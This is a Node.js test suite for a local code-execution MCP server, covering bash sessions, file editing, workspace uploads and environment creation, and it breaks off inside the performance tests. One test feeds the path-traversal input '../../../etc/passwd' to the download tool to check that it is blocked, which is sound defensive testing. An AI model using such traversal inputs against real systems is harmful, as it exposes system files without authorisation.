#!/usr/bin/env node

/**
 * Comprehensive Test Suite for Advanced Local Code Execution MCP Server
 *
 * Tests all 4 core tools with comprehensive scenarios:
 * - bash_execution: Shell command execution with session persistence
 * - file_editor: Advanced file manipulation with syntax validation
 * - workspace_manager: Project isolation and file transfer
 * - environment_controller: Development environment management
 */

import { spawn } from 'child_process';
import { promises as fs } from 'fs';
import { join, dirname } from 'path';
import { fileURLToPath } from 'url';
import { performance } from 'perf_hooks';
import { randomUUID } from 'crypto';

const __filename = fileURLToPath(import.meta.url);
const __dirname = dirname(__filename);

// Test configuration
const TEST_CONFIG = {
  server_path: join(__dirname, 'index.js'),
  timeout: 30000,
  max_concurrent_tests: 5,
  performance_thresholds: {
    response_time: 1000, // 1 second max response time
    memory_usage: 100 * 1024 * 1024, // 100MB max memory
  }
};

// Test statistics
const TEST_STATS = {
  total: 0,
  passed: 0,
  failed: 0,
  skipped: 0,
  start_time: null,
  end_time: null,
  performance_metrics: [],
};

// Color output helpers
const colors = {
  reset: '\\x1b[0m',
  green: '\\x1b[32m',
  red: '\\x1b[31m',
  yellow: '\\x1b[33m',
  blue: '\\x1b[34m',
  bold: '\\x1b[1m',
  dim: '\\x1b[2m',
};

function colorize(color, text) {
  return `${colors[color]}${text}${colors.reset}`;
}

// MCP Server Test Client
class MCPTestClient {
  constructor() {
    this.server = null;
    this.messageId = 0;
    this.pendingRequests = new Map();
    this.stdoutBuffer = '';
  }

  async start() {
    return new Promise((resolve, reject) => {
      this.server = spawn('node', [TEST_CONFIG.server_path], {
        stdio: ['pipe', 'pipe', 'pipe']
      });

      this.server.stdout.on('data', (data) => {
        console.error('SERVER STDOUT CHUNK:', data.toString());
        this.stdoutBuffer += data.toString();
        this.processStdoutBuffer();
      });

      this.server.stderr.on('data', (data) => {
        // Server startup messages
        const message = data.toString();
        if (message.includes('running on stdio')) {
          resolve();
        }
      });

      this.server.on('error', reject);

      // Initialize server (LSP-style handshake: initialize -> initialized)
      const initId = this.getNextId();
      const initResolve = (response) => {
        // Send initialized notification once we receive server's initialize result
        this.sendMessage({ jsonrpc: '2.0', method: 'initialized', params: {} });
        resolve();
      };
      this.pendingRequests.set(initId, { resolve: initResolve, reject });
      this.sendMessage({
        jsonrpc: '2.0',
        id: initId,
        method: 'initialize',
        params: {
          protocolVersion: '2024-11-05',
          capabilities: {},
          clientInfo: {
            name: 'mcp-test-client',
            version: '1.0.0'
          }
        }
      });
    });
  }

  async stop() {
    if (this.server) {
      this.server.kill();
      this.server = null;
    }
  }

  getNextId() {
    return ++this.messageId;
  }

  sendMessage(message) {
    if (this.server && this.server.stdin.writable) {
      this.server.stdin.write(JSON.stringify(message) + '\n');
    }
  }

  handleResponse(response) {
    if (response.id && this.pendingRequests.has(response.id)) {
      const { resolve } = this.pendingRequests.get(response.id);
      this.pendingRequests.delete(response.id);
      resolve(response);
    }
  }

  async callTool(name, args = {}, timeout = TEST_CONFIG.timeout) {
    return new Promise((resolve, reject) => {
      const id = this.getNextId();
      const startTime = performance.now();

      this.pendingRequests.set(id, { resolve, reject });

      const timer = setTimeout(() => {
        this.pendingRequests.delete(id);
        reject(new Error(`Tool call timeout: ${name}`));
      }, timeout);

      this.sendMessage({
        jsonrpc: '2.0',
        id,
        method: 'tools/call',
        params: {
          name,
          arguments: args
        }
      });

      // Override resolve to capture performance metrics
      const originalResolve = this.pendingRequests.get(id).resolve;
      this.pendingRequests.set(id, {
        resolve: (response) => {
          clearTimeout(timer);
          const endTime = performance.now();
          const responseTime = endTime - startTime;

          TEST_STATS.performance_metrics.push({
            tool: name,
            response_time: responseTime,
            timestamp: Date.now()
          });

          originalResolve(response);
        },
        reject
      });
    });
  }

  async listTools() {
    return new Promise((resolve, reject) => {
      const id = this.getNextId();
      this.pendingRequests.set(id, { resolve, reject });

      this.sendMessage({
        jsonrpc: '2.0',
        id,
        method: 'tools/list',
        params: {}
      });

      setTimeout(() => {
        if (this.pendingRequests.has(id)) {
          this.pendingRequests.delete(id);
          reject(new Error('List tools timeout'));
        }
      }, TEST_CONFIG.timeout);
    });
  }

  processStdoutBuffer() {
    while (true) {
      const newlineIndex = this.stdoutBuffer.indexOf('\n');
      if (newlineIndex === -1) return;
      const line = this.stdoutBuffer.slice(0, newlineIndex).replace(/\r$/, '');
      this.stdoutBuffer = this.stdoutBuffer.slice(newlineIndex + 1);
      if (!line.trim()) continue;
      try {
        const response = JSON.parse(line);
        this.handleResponse(response);
      } catch (err) {
        // ignore non-JSON diagnostic lines
      }
    }
  }
}

// Test Framework
class TestFramework {
  constructor() {
    this.tests = [];
    this.client = new MCPTestClient();
  }

  describe(description, testFn) {
    const suite = {
      description,
      tests: [],
      beforeEach: null,
      afterEach: null
    };

    const context = {
      test: (name, fn) => suite.tests.push({ name, fn }),
      beforeEach: (fn) => suite.beforeEach = fn,
      afterEach: (fn) => suite.afterEach = fn
    };

    testFn(context);
    this.tests.push(suite);
  }

  async run() {
    console.log(colorize('bold', '\\n🚀 Starting Advanced Code Execution MCP Server Tests\\n'));

    TEST_STATS.start_time = Date.now();

    try {
      await this.client.start();
      console.log(colorize('green', '✅ MCP Server started successfully\\n'));

      for (const suite of this.tests) {
        await this.runSuite(suite);
      }
    } catch (error) {
      console.error(colorize('red', `❌ Failed to start MCP server: ${error.message}`));
      return false;
    } finally {
      await this.client.stop();
    }

    TEST_STATS.end_time = Date.now();
    this.printSummary();

    return TEST_STATS.failed === 0;
  }

  async runSuite(suite) {
    console.log(colorize('blue', `📋 ${suite.description}`));

    for (const test of suite.tests) {
      TEST_STATS.total++;

      try {
        if (suite.beforeEach) {
          await suite.beforeEach();
        }

        const startTime = performance.now();
        await test.fn(this.client);
        const endTime = performance.now();

        TEST_STATS.passed++;
        console.log(colorize('green', `  ✅ ${test.name} (${Math.round(endTime - startTime)}ms)`));

        if (suite.afterEach) {
          await suite.afterEach();
        }
      } catch (error) {
        TEST_STATS.failed++;
        console.log(colorize('red', `  ❌ ${test.name}: ${error.message}`));
        if (process.env.VERBOSE) {
          console.log(colorize('dim', `     ${error.stack}`));
        }
      }
    }
    console.log('');
  }

  printSummary() {
    const duration = TEST_STATS.end_time - TEST_STATS.start_time;
    const avgResponseTime = TEST_STATS.performance_metrics.length > 0
      ? TEST_STATS.performance_metrics.reduce((sum, m) => sum + m.response_time, 0) / TEST_STATS.performance_metrics.length
      : 0;

    console.log(colorize('bold', '📊 Test Results Summary'));
    console.log(`━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━`);
    console.log(`Total Tests:    ${TEST_STATS.total}`);
    console.log(colorize('green', `Passed:         ${TEST_STATS.passed}`));
    console.log(colorize('red', `Failed:         ${TEST_STATS.failed}`));
    console.log(colorize('yellow', `Skipped:        ${TEST_STATS.skipped}`));
    console.log(`Duration:       ${Math.round(duration)}ms`);
    console.log(`Avg Response:   ${Math.round(avgResponseTime)}ms`);
    console.log(`Success Rate:   ${Math.round((TEST_STATS.passed / TEST_STATS.total) * 100)}%`);

    if (TEST_STATS.failed === 0) {
      console.log(colorize('green', '\\n🎉 All tests passed!'));
    } else {
      console.log(colorize('red', `\\n💥 ${TEST_STATS.failed} test(s) failed!`));
    }

    // Performance analysis
    if (TEST_STATS.performance_metrics.length > 0) {
      console.log(colorize('blue', '\\n⚡ Performance Analysis'));
      console.log(`━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━`);

      const toolStats = {};
      for (const metric of TEST_STATS.performance_metrics) {
        if (!toolStats[metric.tool]) {
          toolStats[metric.tool] = [];
        }
        toolStats[metric.tool].push(metric.response_time);
      }

      for (const [tool, times] of Object.entries(toolStats)) {
        const avg = times.reduce((sum, time) => sum + time, 0) / times.length;
        const max = Math.max(...times);
        const min = Math.min(...times);

        console.log(`${tool.padEnd(20)} avg: ${Math.round(avg).toString().padStart(4)}ms  max: ${Math.round(max).toString().padStart(4)}ms  min: ${Math.round(min).toString().padStart(4)}ms`);

        if (avg > TEST_CONFIG.performance_thresholds.response_time) {
          console.log(colorize('yellow', `  ⚠️  Performance warning: Average response time exceeds threshold`));
        }
      }
    }
  }
}

// Test Data Generators
class TestDataGenerator {
  static randomString(length = 10) {
    return Math.random().toString(36).substring(2, length + 2);
  }

  static randomFileName(extension = 'txt') {
    return `test_${this.randomString(8)}.${extension}`;
  }

  static sampleCode(language = 'javascript') {
    const samples = {
      javascript: `console.log('Hello, World!');\\n\\nfunction add(a, b) {\\n  return a + b;\\n}\\n\\nmodule.exports = { add };`,
      python: `#!/usr/bin/env python3\\n\\ndef main():\\n    print('Hello, World!')\\n    return add(2, 3)\\n\\ndef add(a, b):\\n    return a + b\\n\\nif __name__ == '__main__':\\n    main()`,
      go: `package main\\n\\nimport "fmt"\\n\\nfunc main() {\\n    fmt.Println("Hello, World!")\\n    result := add(2, 3)\\n    fmt.Println("Result:", result)\\n}\\n\\nfunc add(a, b int) int {\\n    return a + b\\n}`,
      json: `{\\n  "name": "test-project",\\n  "version": "1.0.0",\\n  "description": "Test project",\\n  "main": "index.js",\\n  "scripts": {\\n    "start": "node index.js"\\n  }\\n}`
    };
    return samples[language] || samples.javascript;
  }

  static createTestFile(filename, content) {
    return {
      name: filename,
      content: content || this.sampleCode(),
      expected_size: (content || this.sampleCode()).length
    };
  }

  static createProjectStructure() {
    return [
      this.createTestFile('package.json', this.sampleCode('json')),
      this.createTestFile('index.js', this.sampleCode('javascript')),
      this.createTestFile('README.md', '# Test Project\\n\\nThis is a test project.'),
      this.createTestFile('src/main.py', this.sampleCode('python')),
      this.createTestFile('src/utils.go', this.sampleCode('go'))
    ];
  }
}

// Test Suites
const framework = new TestFramework();

// Basic Tool Discovery Tests
framework.describe('🔍 Tool Discovery and Basic Functionality', ({ test }) => {
  test('should list all available tools', async (client) => {
    const response = await client.listTools();

    if (response.error) {
      throw new Error(`Tool listing failed: ${response.error.message}`);
    }

    const tools = response.result?.tools || [];
    const expectedTools = ['bash_execution', 'file_editor', 'workspace_manager', 'environment_controller'];

    for (const expectedTool of expectedTools) {
      const found = tools.find(tool => tool.name === expectedTool);
      if (!found) {
        throw new Error(`Missing expected tool: ${expectedTool}`);
      }
    }

    if (tools.length !== expectedTools.length) {
      throw new Error(`Expected ${expectedTools.length} tools, found ${tools.length}`);
    }
  });

  test('should handle invalid tool calls gracefully', async (client) => {
    const response = await client.callTool('nonexistent_tool', {});

    if (!response.error) {
      throw new Error('Expected error for nonexistent tool');
    }
  });
});

// Bash Execution Tests
framework.describe('💻 Bash Execution Tool', ({ test }) => {
  test('should execute simple commands', async (client) => {
    const response = await client.callTool('bash_execution', {
      command: 'echo "Hello, World!"'
    });

    if (response.error) {
      throw new Error(`Bash execution failed: ${response.error.message}`);
    }

    const result = JSON.parse(response.result.content[0].text);
    if (result.return_code !== 0) {
      throw new Error(`Command failed with code: ${result.return_code}`);
    }

    if (!result.stdout.includes('Hello, World!')) {
      throw new Error(`Unexpected output: ${result.stdout}`);
    }
  });

  test('should handle session persistence', async (client) => {
    const sessionId = randomUUID();

    // Set a variable in session
    const response1 = await client.callTool('bash_execution', {
      session_id: sessionId,
      command: 'export TEST_VAR="session_test"'
    });

    if (response1.error || JSON.parse(response1.result.content[0].text).return_code !== 0) {
      throw new Error('Failed to set session variable');
    }

    // Read the variable in same session
    const response2 = await client.callTool('bash_execution', {
      session_id: sessionId,
      command: 'echo $TEST_VAR'
    });

    if (response2.error) {
      throw new Error(`Session persistence test failed: ${response2.error.message}`);
    }

    const result = JSON.parse(response2.result.content[0].text);
    if (!result.stdout.includes('session_test')) {
      throw new Error('Session variable not persisted');
    }
  });

  test('should handle command timeouts', async (client) => {
    const response = await client.callTool('bash_execution', {
      command: 'sleep 2',
      timeout: 1000
    });

    const result = JSON.parse(response.result.content[0].text);
    if (result.return_code === 0) {
      throw new Error('Expected timeout but command succeeded');
    }
  });

  test('should handle background jobs', async (client) => {
    const sessionId = randomUUID();

    const response = await client.callTool('bash_execution', {
      session_id: sessionId,
      command: 'sleep 5 && echo "background done"',
      background: true
    });

    if (response.error) {
      throw new Error(`Background job failed: ${response.error.message}`);
    }

    const result = JSON.parse(response.result.content[0].text);
    if (!result.background || !result.job_id) {
      throw new Error('Background job not properly started');
    }
  });

  test('should handle command errors properly', async (client) => {
    const response = await client.callTool('bash_execution', {
      command: 'nonexistent_command_xyz'
    });

    if (response.error) {
      throw new Error(`Unexpected error: ${response.error.message}`);
    }

    const result = JSON.parse(response.result.content[0].text);
    if (result.return_code === 0) {
      throw new Error('Expected non-zero return code for invalid command');
    }

    if (!result.stderr || result.stderr.trim() === '') {
      throw new Error('Expected stderr output for invalid command');
    }
  });
});

// File Editor Tests
framework.describe('📝 File Editor Tool', ({ test }) => {
  test('should create and view files', async (client) => {
    const sessionId = randomUUID();
    const filename = TestDataGenerator.randomFileName('js');
    const content = TestDataGenerator.sampleCode('javascript');

    // Create file
    const createResponse = await client.callTool('file_editor', {
      session_id: sessionId,
      operation: 'create',
      path: filename,
      file_text: content
    });

    if (createResponse.error) {
      throw new Error(`File creation failed: ${createResponse.error.message}`);
    }

    // View file
    const viewResponse = await client.callTool('file_editor', {
      session_id: sessionId,
      operation: 'view',
      path: filename
    });

    if (viewResponse.error) {
      throw new Error(`File viewing failed: ${viewResponse.error.message}`);
    }

    const viewResult = JSON.parse(viewResponse.result.content[0].text);
    if (viewResult.content !== content) {
      throw new Error('File content mismatch');
    }

    if (viewResult.file_type !== 'javascript') {
      throw new Error(`Unexpected file type: ${viewResult.file_type}`);
    }
  });

  test('should perform string replacement with diff', async (client) => {
    const sessionId = randomUUID();
    const filename = TestDataGenerator.randomFileName('js');
    const originalContent = 'console.log("Hello");\\nconsole.log("World");';
    const searchString = 'Hello';
    const replaceString = 'Hi there';

    // Create file
    await client.callTool('file_editor', {
      session_id: sessionId,
      operation: 'create',
      path: filename,
      file_text: originalContent
    });

    // Replace string
    const replaceResponse = await client.callTool('file_editor', {
      session_id: sessionId,
      operation: 'str_replace',
      path: filename,
      old_str: searchString,
      new_str: replaceString
    });

    if (replaceResponse.error) {
      throw new Error(`String replacement failed: ${replaceResponse.error.message}`);
    }

    const replaceResult = JSON.parse(replaceResponse.result.content[0].text);
    if (!replaceResult.lines || replaceResult.lines.length === 0) {
      throw new Error('No diff generated for replacement');
    }

    if (replaceResult.replacements_made !== 1) {
      throw new Error(`Expected 1 replacement, got ${replaceResult.replacements_made}`);
    }
  });

  test('should edit specific lines', async (client) => {
    const sessionId = randomUUID();
    const filename = TestDataGenerator.randomFileName('py');
    const originalContent = 'line 1\\nline 2\\nline 3\\nline 4';
    const newContent = 'modified line 2';

    // Create file
    await client.callTool('file_editor', {
      session_id: sessionId,
      operation: 'create',
      path: filename,
      file_text: originalContent
    });

    // Edit line 2
    const editResponse = await client.callTool('file_editor', {
      session_id: sessionId,
      operation: 'edit_lines',
      path: filename,
      start_line: 2,
      end_line: 2,
      new_content: newContent
    });

    if (editResponse.error) {
      throw new Error(`Line editing failed: ${editResponse.error.message}`);
    }

    // Verify edit
    const viewResponse = await client.callTool('file_editor', {
      session_id: sessionId,
      operation: 'view',
      path: filename
    });

    const viewResult = JSON.parse(viewResponse.result.content[0].text);
    const lines = viewResult.content.split('\\n');
    if (lines[1] !== newContent) {
      throw new Error('Line edit did not work correctly');
    }
  });

  test('should append to files', async (client) => {
    const sessionId = randomUUID();
    const filename = TestDataGenerator.randomFileName('txt');
    const originalContent = 'Original content';
    const appendContent = '\\nAppended content';

    // Create file
    await client.callTool('file_editor', {
      session_id: sessionId,
      operation: 'create',
      path: filename,
      file_text: originalContent
    });

    // Append content
    const appendResponse = await client.callTool('file_editor', {
      session_id: sessionId,
      operation: 'append',
      path: filename,
      content: appendContent
    });

    if (appendResponse.error) {
      throw new Error(`File append failed: ${appendResponse.error.message}`);
    }

    // Verify append
    const viewResponse = await client.callTool('file_editor', {
      session_id: sessionId,
      operation: 'view',
      path: filename
    });

    const viewResult = JSON.parse(viewResponse.result.content[0].text);
    if (!viewResult.content.includes(originalContent) || !viewResult.content.includes('Appended content')) {
      throw new Error('File append did not work correctly');
    }
  });

  test('should create automatic backups', async (client) => {
    const sessionId = randomUUID();
    const filename = TestDataGenerator.randomFileName('txt');
    const originalContent = 'Original content for backup test';

    // Create file
    await client.callTool('file_editor', {
      session_id: sessionId,
      operation: 'create',
      path: filename,
      file_text: originalContent
    });

    // Create explicit backup
    const backupResponse = await client.callTool('file_editor', {
      session_id: sessionId,
      operation: 'backup',
      path: filename
    });

    if (backupResponse.error) {
      throw new Error(`Backup creation failed: ${backupResponse.error.message}`);
    }

    const backupResult = JSON.parse(backupResponse.result.content[0].text);
    if (!backupResult.backup_created || !backupResult.backup_path) {
      throw new Error('Backup not properly created');
    }
  });

  test('should validate syntax for different file types', async (client) => {
    const sessionId = randomUUID();
    const validJSON = '{"name": "test", "version": "1.0.0"}';
    const invalidJSON = '{"name": "test", "version":}';

    // Test valid JSON
    const validResponse = await client.callTool('file_editor', {
      session_id: sessionId,
      operation: 'create',
      path: 'valid.json',
      file_text: validJSON
    });

    if (validResponse.error) {
      throw new Error('Valid JSON was rejected');
    }

    // Test invalid JSON
    const invalidResponse = await client.callTool('file_editor', {
      session_id: sessionId,
      operation: 'create',
      path: 'invalid.json',
      file_text: invalidJSON
    });

    if (!invalidResponse.error) {
      throw new Error('Invalid JSON was not caught');
    }
  });

  test('should handle file not found errors', async (client) => {
    const sessionId = randomUUID();

    const response = await client.callTool('file_editor', {
      session_id: sessionId,
      operation: 'view',
      path: 'nonexistent_file.txt'
    });

    if (!response.error) {
      throw new Error('Expected error for nonexistent file');
    }

    if (!response.error.message.includes('File not found')) {
      throw new Error('Wrong error message for nonexistent file');
    }
  });
});

// Workspace Manager Tests
framework.describe('🏢 Workspace Manager Tool', ({ test }) => {
  test('should list workspace contents', async (client) => {
    const sessionId = randomUUID();

    const response = await client.callTool('workspace_manager', {
      session_id: sessionId,
      operation: 'list_workspace',
      path: '/',
      recursive: true,
      show_hidden: false,
      include_stats: true
    });

    if (response.error) {
      throw new Error(`Workspace listing failed: ${response.error.message}`);
    }

    const result = JSON.parse(response.result.content[0].text);
    if (!result.success || !Array.isArray(result.items)) {
      throw new Error('Invalid workspace listing response');
    }
  });

  test('should upload and download files', async (client) => {
    const sessionId = randomUUID();
    const filename = TestDataGenerator.randomFileName('txt');
    const content = 'Test upload content with special characters: àáâãäå';

    // Upload file
    const uploadResponse = await client.callTool('workspace_manager', {
      session_id: sessionId,
      operation: 'upload_file',
      file_path: filename,
      content: content,
      encoding: 'utf-8'
    });

    if (uploadResponse.error) {
      throw new Error(`File upload failed: ${uploadResponse.error.message}`);
    }

    // Download file
    const downloadResponse = await client.callTool('workspace_manager', {
      session_id: sessionId,
      operation: 'download_file',
      file_path: filename,
      encoding: 'utf-8'
    });

    if (downloadResponse.error) {
      throw new Error(`File download failed: ${downloadResponse.error.message}`);
    }

    const downloadResult = JSON.parse(downloadResponse.result.content[0].text);
    if (downloadResult.content !== content) {
      throw new Error('Downloaded content does not match uploaded content');
    }
  });

  test('should create and manage projects', async (client) => {
    const sessionId = randomUUID();
    const projectName = `test_project_${TestDataGenerator.randomString(6)}`;

    // Create project
    const createResponse = await client.callTool('workspace_manager', {
      session_id: sessionId,
      operation: 'create_project',
      project_name: projectName,
      template: 'nodejs',
      description: 'Test project for automated testing'
    });

    if (createResponse.error) {
      throw new Error(`Project creation failed: ${createResponse.error.message}`);
    }

    const createResult = JSON.parse(createResponse.result.content[0].text);
    if (!createResult.success || createResult.project_name !== projectName) {
      throw new Error('Project not created correctly');
    }

    // List workspace to verify project structure
    const listResponse = await client.callTool('workspace_manager', {
      session_id: sessionId,
      operation: 'list_workspace',
      path: `/projects/${projectName}`,
      recursive: true
    });

    if (listResponse.error) {
      throw new Error(`Project listing failed: ${listResponse.error.message}`);
    }

    const listResult = JSON.parse(listResponse.result.content[0].text);
    const fileNames = listResult.items.map(item => item.name);

    // Verify Node.js project template files
    const expectedFiles = ['package.json', 'README.md'];
    for (const expectedFile of expectedFiles) {
      if (!fileNames.includes(expectedFile)) {
        throw new Error(`Missing expected project file: ${expectedFile}`);
      }
    }
  });

  test('should handle binary file uploads', async (client) => {
    const sessionId = randomUUID();
    const filename = 'test_image.png';
    // Simple PNG header as base64
    const pngHeader = 'iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mP8/5+hHgAHggJ/PchI7wAAAABJRU5ErkJggg==';

    const uploadResponse = await client.callTool('workspace_manager', {
      session_id: sessionId,
      operation: 'upload_file',
      file_path: filename,
      content: pngHeader,
      encoding: 'base64'
    });

    if (uploadResponse.error) {
      throw new Error(`Binary file upload failed: ${uploadResponse.error.message}`);
    }

    const downloadResponse = await client.callTool('workspace_manager', {
      session_id: sessionId,
      operation: 'download_file',
      file_path: filename,
      encoding: 'base64'
    });

    if (downloadResponse.error) {
      throw new Error(`Binary file download failed: ${downloadResponse.error.message}`);
    }

    const downloadResult = JSON.parse(downloadResponse.result.content[0].text);
    if (downloadResult.content !== pngHeader) {
      throw new Error('Binary content corruption during upload/download');
    }
  });

  test('should enforce file size limits', async (client) => {
    const sessionId = randomUUID();
    const filename = 'large_file.txt';
    const largeContent = 'x'.repeat(200 * 1024 * 1024); // 200MB

    const response = await client.callTool('workspace_manager', {
      session_id: sessionId,
      operation: 'upload_file',
      file_path: filename,
      content: largeContent,
      validate_size: true
    });

    if (!response.error) {
      throw new Error('Expected error for oversized file');
    }

    if (!response.error.message.includes('too large')) {
      throw new Error('Wrong error message for oversized file');
    }
  });

  test('should prevent path traversal attacks', async (client) => {
    const sessionId = randomUUID();
    const maliciousPath = '../../../etc/passwd';

    const response = await client.callTool('workspace_manager', {
      session_id: sessionId,
      operation: 'download_file',
      file_path: maliciousPath
    });

    if (!response.error) {
      throw new Error('Path traversal attack was not prevented');
    }
  });
});

// Environment Controller Tests
framework.describe('🌍 Environment Controller Tool', ({ test }) => {
  test('should create Python environment', async (client) => {
    const sessionId = randomUUID();
    const envName = `python_env_${TestDataGenerator.randomString(6)}`;

    const response = await client.callTool('environment_controller', {
      session_id: sessionId,
      operation: 'create_env',
      env_name: envName,
      env_type: 'python',
      python_version: '3.11',
      packages: ['requests', 'numpy']
    });

    if (response.error) {
      throw new Error(`Python environment creation failed: ${response.error.message}`);
    }

    const result = JSON.parse(response.result.content[0].text);
    if (!result.success || result.environment.name !== envName) {
      throw new Error('Python environment not created correctly');
    }

    if (result.environment.type !== 'python') {
      throw new Error('Wrong environment type');
    }
  });

  test('should create Node.js environment', async (client) => {
    const sessionId = randomUUID();
    const envName = `nodejs_env_${TestDataGenerator.randomString(6)}`;

    const response = await client.callTool('environment_controller', {
      session_id: sessionId,
      operation: 'create_env',
      env_name: envName,
      env_type: 'nodejs',
      node_version: '18',
      packages: ['express', 'lodash']
    });

    if (response.error) {
      throw new Error(`Node.js environment creation failed: ${response.error.message}`);
    }

    const result = JSON.parse(response.result.content[0].text);
    if (!result.success || result.environment.name !== envName) {
      throw new Error('Node.js environment not created correctly');
    }
  });

  test('should create Go environment', async (client) => {
    const sessionId = randomUUID();
    const envName = `go_env_${TestDataGenerator.randomString(6)}`;

    const response = await client.callTool('environment_controller', {
      session_id: sessionId,
      operation: 'create_env',
      env_name: envName,
      env_type: 'go',
      packages: ['github.com/gin-gonic/gin', 'github.com/gorilla/mux']
    });

    if (response.error) {
      throw new Error(`Go environment creation failed: ${response.error.message}`);
    }

    const result = JSON.parse(response.result.content[0].text);
    if (!result.success || result.environment.name !== envName) {
      throw new Error('Go environment not created correctly');
    }
  });

  test('should list environments', async (client) => {
    const sessionId = randomUUID();

    // Create a test environment first
    await client.callTool('environment_controller', {
      session_id: sessionId,
      operation: 'create_env',
      env_name: 'list_test_env',
      env_type: 'python'
    });

    // List environments
    const response = await client.callTool('environment_controller', {
      session_id: sessionId,
      operation: 'list_envs'
    });

    if (response.error) {
      throw new Error(`Environment listing failed: ${response.error.message}`);
    }

    const result = JSON.parse(response.result.content[0].text);
    if (!result.success || !Array.isArray(result.environments)) {
      throw new Error('Invalid environment listing response');
    }

    const found = result.environments.find(env => env.name === 'list_test_env');
    if (!found) {
      throw new Error('Created environment not found in listing');
    }
  });

  test('should activate environments', async (client) => {
    const sessionId = randomUUID();
    const envName = `activate_test_${TestDataGenerator.randomString(6)}`;

    // Create environment
    await client.callTool('environment_controller', {
      session_id: sessionId,
      operation: 'create_env',
      env_name: envName,
      env_type: 'python'
    });

    // Activate environment
    const response = await client.callTool('environment_controller', {
      session_id: sessionId,
      operation: 'activate_env',
      env_name: envName
    });

    if (response.error) {
      throw new Error(`Environment activation failed: ${response.error.message}`);
    }

    const result = JSON.parse(response.result.content[0].text);
    if (!result.success || !result.activated_environment) {
      throw new Error('Environment not properly activated');
    }

    if (result.activated_environment.name !== envName) {
      throw new Error('Wrong environment activated');
    }
  });

  test('should handle invalid environment types', async (client) => {
    const sessionId = randomUUID();

    const response = await client.callTool('environment_controller', {
      session_id: sessionId,
      operation: 'create_env',
      env_name: 'invalid_env',
      env_type: 'invalid_type'
    });

    if (!response.error) {
      throw new Error('Expected error for invalid environment type');
    }

    if (!response.error.message.includes('Unsupported environment type')) {
      throw new Error('Wrong error message for invalid environment type');
    }
  });
});

// Integration Tests
framework.describe('🔗 Integration and Workflow Tests', ({ test }) => {
  test('should support complete development workflow', async (client) => {
    const sessionId = randomUUID();
    const projectName = `workflow_test_${TestDataGenerator.randomString(6)}`;
    const envName = `workflow_env_${TestDataGenerator.randomString(6)}`;

    // 1. Create project workspace
    const projectResponse = await client.callTool('workspace_manager', {
      session_id: sessionId,
      operation: 'create_project',
      project_name: projectName,
      template: 'python'
    });

    if (projectResponse.error) {
      throw new Error(`Workflow test: Project creation failed`);
    }

    // 2. Create development environment
    const envResponse = await client.callTool('environment_controller', {
      session_id: sessionId,
      operation: 'create_env',
      env_name: envName,
      env_type: 'python',
      packages: ['flask', 'requests']
    });

    if (envResponse.error) {
      throw new Error(`Workflow test: Environment creation failed`);
    }

    // 3. Activate environment
    const activateResponse = await client.callTool('environment_controller', {
      session_id: sessionId,
      operation: 'activate_env',
      env_name: envName
    });

    if (activateResponse.error) {
      throw new Error(`Workflow test: Environment activation failed`);
    }

    // 4. Create application file
    const appCode = `from flask import Flask\\n\\napp = Flask(__name__)\\n\\n@app.route('/')\\ndef hello():\\n    return 'Hello from workflow test!'\\n\\nif __name__ == '__main__':\\n    app.run(debug=True)`;

    const fileResponse = await client.callTool('file_editor', {
      session_id: sessionId,
      operation: 'create',
      path: `projects/${projectName}/app.py`,
      file_text: appCode
    });

    if (fileResponse.error) {
      throw new Error(`Workflow test: File creation failed`);
    }

    // 5. Test file with bash command (syntax check)
    const bashResponse = await client.callTool('bash_execution', {
      session_id: sessionId,
      command: `cd projects/${projectName} && python -m py_compile app.py`
    });

    if (bashResponse.error) {
      throw new Error(`Workflow test: Python syntax check failed`);
    }

    const bashResult = JSON.parse(bashResponse.result.content[0].text);
    if (bashResult.return_code !== 0) {
      throw new Error(`Workflow test: Python syntax errors detected`);
    }

    // 6. List final project structure
    const listResponse = await client.callTool('workspace_manager', {
      session_id: sessionId,
      operation: 'list_workspace',
      path: `/projects/${projectName}`,
      recursive: true
    });

    if (listResponse.error) {
      throw new Error(`Workflow test: Final project listing failed`);
    }

    const listResult = JSON.parse(listResponse.result.content[0].text);
    const hasAppFile = listResult.items.some(item => item.name === 'app.py');

    if (!hasAppFile) {
      throw new Error('Workflow test: Created application file not found');
    }
  });

  test('should handle concurrent sessions', async (client) => {
    const sessions = Array.from({ length: 3 }, () => randomUUID());
    const promises = [];

    // Create concurrent file operations
    for (let i = 0; i < sessions.length; i++) {
      const sessionId = sessions[i];
      const filename = `concurrent_test_${i}.txt`;
      const content = `Session ${i} content`;

      promises.push(
        client.callTool('file_editor', {
          session_id: sessionId,
          operation: 'create',
          path: filename,
          file_text: content
        })
      );
    }

    const results = await Promise.all(promises);

    // Verify all operations succeeded
    for (let i = 0; i < results.length; i++) {
      if (results[i].error) {
        throw new Error(`Concurrent test: Session ${i} failed`);
      }
    }

    // Verify session isolation
    for (let i = 0; i < sessions.length; i++) {
      const sessionId = sessions[i];
      const filename = `concurrent_test_${i}.txt`;

      const viewResponse = await client.callTool('file_editor', {
        session_id: sessionId,
        operation: 'view',
        path: filename
      });

      if (viewResponse.error) {
        throw new Error(`Concurrent test: File verification failed for session ${i}`);
      }

      const viewResult = JSON.parse(viewResponse.result.content[0].text);
      if (!viewResult.content.includes(`Session ${i} content`)) {
        throw new Error(`Concurrent test: Session isolation failed for session ${i}`);
      }
    }
  });

  test('should handle error recovery and cleanup', async (client) => {
    const sessionId = randomUUID();

    // Attempt operation that should fail
    const failResponse = await client.callTool('file_editor', {
      session_id: sessionId,
      operation: 'str_replace',
      path: 'nonexistent_file.txt',
      old_str: 'test',
      new_str: 'replacement'
    });

    if (!failResponse.error) {
      throw new Error('Expected operation to fail');
    }

    // Verify session still works after error
    const recoverResponse = await client.callTool('file_editor', {
      session_id: sessionId,
      operation: 'create',
      path: 'recovery_test.txt',
      file_text: 'Recovery successful'
    });

    if (recoverResponse.error) {
      throw new Error('Session failed to recover after error');
    }

    const viewResponse = await client.callTool('file_editor', {
      session_id: sessionId,
      operation: 'view',
      path: 'recovery_test.txt'
    });

    if (viewResponse.error) {
      throw new Error('Session recovery verification failed');
    }

    const viewResult = JSON.parse(viewResponse.result.content[0].text);
    if (!viewResult.content.includes('Recovery successful')) {
      throw new Error('Session state corrupted after error');
    }
  });
});

// Performance and Load Tests
framework.describe('⚡ Performance and Load Tests', ({ test }) => {
  test('should meet performance benchmarks', async (client) => {
